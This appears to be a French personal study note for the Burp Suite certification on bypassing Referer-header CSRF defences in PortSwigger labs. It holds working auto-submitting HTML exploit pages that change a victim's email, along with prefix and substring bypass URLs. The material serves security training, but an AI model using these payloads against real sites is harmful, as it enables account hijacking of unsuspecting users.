---
tags: [bscp, client-side, csrf, referer]
niveau: practitioner
statut: en cours
---
# CSRF - Bypass de validation du Referer

## En bref
- Certaines applications vérifient que l'en-tête `Referer` commence ou contient leur propre domaine, en remplacement ou en complément d'un jeton CSRF.
- `Referer` (mal orthographié dans la spec HTTP) est ajouté automatiquement par le navigateur, sauf si une Referrer Policy le supprime ou le modifie.
- La validation est rarement correcte : absence tolérée, correspondance par sous-chaîne, correspondance par préfixe, insensibilité à la casse. Chaque erreur a son contournement.

## Référence : Referrer Policy
Comportements courants côté navigateur selon la politique :

| Politique | Requête same-origin | Requête cross-origin |
| --- | --- | --- |
| `no-referrer` | aucun Referer | aucun Referer |
| `origin` | origine seule | origine seule |
| `strict-origin` | origine seule (sauf HTTPS → HTTP) | origine seule (sauf HTTPS → HTTP) |
| `same-origin` | URL complète | aucun Referer |
| `strict-origin-when-cross-origin` (défaut moderne) | URL complète (sauf HTTPS → HTTP) | origine seule (sauf HTTPS → HTTP) |
| `unsafe-url` | URL complète | URL complète |

Par défaut cross-origin, seul le scheme+host+port est envoyé. Pour faire passer une query string ou un path, il faut `unsafe-url`.

## Détection
Dans Burp Repeater, avec une session valide, sur l'action sensible :
1. Requête originale avec Referer naturel : `302` ou `200` (référence).
2. `Referer: https://evil.net/foo` : `400` si le header est validé.
3. Referer entièrement supprimé : `302` ou `400`.
   - `302` = validation seulement si présent.
   - `400` = absence rejetée (passer aux étapes 4 et 5).
4. `Referer: https://evil.net/?<lab-domain>` : `302` révèle une correspondance par sous-chaîne.
5. `Referer: https://<lab-domain>.attacker.net/` : `302` révèle une correspondance par préfixe.
6. `Referer: HTTPS://<LAB-DOMAIN>/...` : `302` révèle une comparaison insensible à la casse mal conçue (rare mais à tester).

## Variantes et exploits

### REFERER-1 - Absence tolérée
Serveur : accepte quand `Referer` n'est pas présent. Exploit : supprimer le Referer avec `<meta name="referrer" content="no-referrer">`.

```html
<!-- REFERER-1 absence toleree -->
<html>
<head>
  <meta name="referrer" content="no-referrer">
</head>
<body>
  <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
  </form>
  <script>document.forms[0].submit();</script>
</body>
</html>
```

### REFERER-2 - Correspondance par sous-chaîne, absence rejetée
Serveur : `if lab_domain in referer`. L'absence est rejetée, mais n'importe quelle occurrence du lab domain dans la valeur passe. Exploit : glisser le lab domain dans la query string de l'URL de l'exploit server, et forcer la Referrer Policy en `unsafe-url` pour que le navigateur transmette la query cross-origin.

```html
<!-- REFERER-2 sous-chaine via unsafe-url + pushState -->
<html>
<head>
  <meta name="referrer" content="unsafe-url">
</head>
<body>
  <script>
    history.pushState("", "", "/?<lab-id>.web-security-academy.net");
  </script>
  <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
  </form>
  <script>document.forms[0].submit();</script>
</body>
</html>
```
Pourquoi `history.pushState()` : l'URL servie par l'exploit server est `https://<exploit-id>.exploit-server.net/exploit`. Elle ne contient pas le lab domain. `pushState` réécrit l'URL visible du document sans navigation, et c'est cette URL qui sera dans le `Referer` du submit suivant.

### REFERER-3 - Correspondance par préfixe
Serveur : `if referer.startsWith("https://<lab-domain>")`. Exploit : utiliser le lab domain comme sous-domaine d'un domaine attaquant.

```
https://<lab-id>.web-security-academy.net.attacker-controlled.net/csrf-attack
```
En pratique sur PortSwigger, impossible (pas de contrôle DNS fourni). En engagement réel, cette technique exige un domaine où l'attaquant peut créer des sous-domaines arbitraires.

### REFERER-4 - Correspondance insensible à la casse mal implémentée
Rare. Le serveur normalise la casse d'un côté seulement de la comparaison. Exploit : forcer la casse dans le Referer (`HTTPS://<LAB-DOMAIN>/`). Peu de chances en lab, à essayer en engagement comme variante de REFERER-3.

## Pièges
- `<meta name="referrer">` prend deux `r` à `referrer`, contrairement à l'en-tête HTTP `Referer`. Confusion classique.
- `history.pushState()` doit s'exécuter avant `document.forms[0].submit()`. L'ordre des `<script>` dans le HTML garantit ça.
- `unsafe-url` concerne la page qui émet la requête, pas la page qui la reçoit. Donc à poser côté exploit server.
- Sur plusieurs labs, même `POST /login` exige un Referer valide. Pour tester en Repeater, remettre manuellement un `Referer: https://<lab-id>.web-security-academy.net/login` avant de pouvoir compléter la session.
- Un en-tête `Referrer-Policy` dans la réponse de l'exploit server (plutôt qu'une `<meta>`) marche aussi. La `<meta>` est plus simple à poser depuis l'interface PortSwigger.
- Certains navigateurs retirent la fragment (`#...`) du Referer, et selon la politique, aussi la query. `unsafe-url` garde tout.

## Labs liés
- *CSRF where Referer validation depends on header being present* (voir [[CSRF]], Lab 10).
- *CSRF with broken Referer validation* (Lab 11).

## Liens
- [[CSRF]] : note principale.
- [[Payloads-cheatsheet]] : références `CSRF-R*`.
